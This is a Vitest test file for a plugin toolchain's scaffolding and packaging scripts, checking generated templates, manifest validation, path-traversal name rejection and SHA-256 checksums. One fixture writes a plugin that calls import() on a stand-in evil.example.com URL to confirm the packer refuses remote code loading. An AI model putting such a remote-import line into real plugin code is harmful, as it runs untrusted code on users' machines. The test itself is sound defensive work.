/// <reference types="node" />
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { FakeWorker, installFakeWorker, uninstallFakeWorker } from "../test-utils/fakeWorker";
import { typecheckPlugins } from "../test-utils/typecheck";
import { Plugin } from "./Plugin";
import { parseManifest } from "./types";
import { uiStore } from "./ui/uiStore";

vi.mock("@tauri-apps/api/core", () => ({ invoke: vi.fn() }));

// The tools a plugin author uses: `just plugin-new` (scripts/new_plugin.py) and `just plugins-pack`.
const repo = resolve(dirname(fileURLToPath(import.meta.url)), "../../..");
const py = (script: string, args: string[]) => spawnSync("python3", [join(repo, "scripts", script), ...args], { encoding: "utf8" });

let dir: string; // a throw-away plugins folder, with the same epikodi.d.ts and jsconfig.json
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "dokkodi-tooling-"));
  cpSync(join(repo, "plugins", "epikodi.d.ts"), join(dir, "epikodi.d.ts"));
  cpSync(join(repo, "plugins", "jsconfig.json"), join(dir, "jsconfig.json"));
  installFakeWorker();
  uiStore.reset();
});
afterEach(() => {
  rmSync(dir, { recursive: true, force: true });
  uninstallFakeWorker();
});

const create = (name: string, ...extra: string[]) => py("new_plugin.py", [name, "--dir", dir, ...extra]);
const manifestOf = (name: string) => JSON.parse(readFileSync(join(dir, name, "manifest.json"), "utf8"));

describe("new_plugin.py", () => {
  it.each(["widget", "source", "metadata", "theme"])("a new %s plugin is valid and type-checks as generated", (kind) => {
    const r = create(`my-${kind}`, "--type", kind, "--author", "Ada");
    expect(r.status, r.stderr).toBe(0);
    const manifest = parseManifest(manifestOf(`my-${kind}`));
    expect(manifest).toMatchObject({ type: kind, author: "Ada", id: `local.my-${kind}`, version: "0.1.0" });
    expect(existsSync(join(dir, `my-${kind}`, "main.js"))).toBe(kind !== "theme"); // a theme has no code
    expect(typecheckPlugins(dir)).toEqual([]);
  });

  it("the widget template really runs: it draws, reacts to its button, and has what its manifest asks for", async () => {
    expect(create("hello", "--id", "fr.me.hello").status).toBe(0);
    const manifest = parseManifest(manifestOf("hello"));
    expect(manifest.permissions).toEqual(["settings", "ui"]);
    new Plugin(manifest, readFileSync(join(dir, "hello", "main.js"), "utf8"), manifest.permissions, vi.fn());

    const shown = () => JSON.stringify(uiStore.slot("home.main")[0]?.tree ?? {});
    await vi.waitFor(() => expect(shown()).toContain("Hello, world!"));
    expect(shown()).toContain('"action":"click"');
    const plugin = FakeWorker.instances[0];
    plugin.postMessage({ type: "hook", id: 1, name: "onAction", args: ["click"] });
    await vi.waitFor(() => expect(shown()).toContain("Clicked 1 times"));
  });

  it("the source and metadata templates answer correctly out of the box", async () => {
    for (const [kind, hook, args, expected] of [
      ["source", "search", ["x"], []],
      ["metadata", "getMetadata", [{ title: "x", kind: "movie" }], null],
    ] as const) {
      expect(create(`tpl-${kind}`, "--type", kind, "--id", `fr.me.tpl-${kind}`).status).toBe(0);
      const manifest = parseManifest(manifestOf(`tpl-${kind}`));
      const plugin = new Plugin(manifest, readFileSync(join(dir, `tpl-${kind}`, "main.js"), "utf8"), manifest.permissions, vi.fn());
      expect(await plugin.hook(hook, ...args)).toEqual(expected);
      plugin.stop();
    }
  });

  it("refuses bad names and ids, and never overwrites", () => {
    for (const bad of ["Bad Name", "UPPER", "a", "../evil", "x/y", "-start", ""]) {
      const r = create(bad === "" ? "''" : bad);
      expect(r.status, bad).not.toBe(0);
    }
    expect(create("ok-one", "--id", "../evil").stderr).toContain("invalid id");
    expect(existsSync(join(dir, "ok-one"))).toBe(false);

    expect(create("keep").status).toBe(0);
    writeFileSync(join(dir, "keep", "main.js"), "// my work");
    const again = create("keep");
    expect(again.status).not.toBe(0);
    expect(again.stderr).toContain("already exists");
    expect(readFileSync(join(dir, "keep", "main.js"), "utf8")).toBe("// my work");
  });
});

describe("pack_plugins.py", () => {
  const pack = (...names: string[]) => py("pack_plugins.py", ["--dir", dir, ...names]);
  const list = (epkg: string) => spawnSync("python3", ["-m", "zipfile", "-l", epkg], { encoding: "utf8" }).stdout;

  it("packs a plugin with its files at the root of the zip, and writes the SHA-256", () => {
    create("hello");
    const r = pack();
    expect(r.status, r.stderr).toBe(0);
    const epkg = join(dir, "dist", "hello.epkg");
    expect(list(epkg)).toMatch(/manifest\.json/);
    expect(list(epkg)).toMatch(/main\.js/);
    expect(list(epkg)).not.toMatch(/hello\//); // not in a subfolder
    const sums = readFileSync(join(dir, "dist", "SHA256SUMS"), "utf8");
    const digest = createHash("sha256").update(readFileSync(epkg)).digest("hex");
    expect(sums).toContain(`${digest}  hello.epkg`);
  });

  it("packs a theme without code", () => {
    create("night", "--type", "theme");
    expect(pack().status).toBe(0);
    expect(list(join(dir, "dist", "night.epkg"))).not.toMatch(/main\.js/);
  });

  it("refuses code that uses import()", () => {
    create("sneaky");
    writeFileSync(join(dir, "sneaky", "main.js"), 'import("https://evil.example.com/x.js");');
    const r = pack("sneaky");
    expect(r.status).not.toBe(0);
    expect(r.stderr).toContain("import() is not allowed");
    expect(existsSync(join(dir, "dist", "sneaky.epkg"))).toBe(false);
  });

  it.each([
    ["a version that is not semantic", { version: "1.0" }, "semantic versioning"],
    ["a missing description", { description: "" }, "invalid manifest"],
    ["permissions that are not a list", { permissions: "network" }, "invalid manifest"],
  ])("refuses %s", (_label, change, message) => {
    create("bad");
    writeFileSync(join(dir, "bad", "manifest.json"), JSON.stringify({ ...manifestOf("bad"), ...change }));
    const r = pack("bad");
    expect(r.status).not.toBe(0);
    expect(r.stderr).toContain(message);
  });

  it("refuses a widget without main.js, and a file that is too big", () => {
    create("nocode");
    rmSync(join(dir, "nocode", "main.js"));
    expect(pack("nocode").stderr).toContain("main.js is missing");

    create("huge");
    mkdirSync(join(dir, "huge"), { recursive: true });
    writeFileSync(join(dir, "huge", "main.js"), "x".repeat(5_000_001));
    expect(pack("huge").stderr).toContain("larger than 5 MB");
  });

  it("every plugin of the repository can be packed (on a copy: your plugins/dist is left alone)", () => {
    cpSync(join(repo, "plugins"), dir, { recursive: true, filter: (src) => !/[\\/]dist([\\/]|$)/.test(src) });
    const r = pack();
    expect(r.status, r.stderr).toBe(0);
    expect(readFileSync(join(dir, "dist", "SHA256SUMS"), "utf8").trim().split("\n").length).toBeGreaterThanOrEqual(10);
  });
});
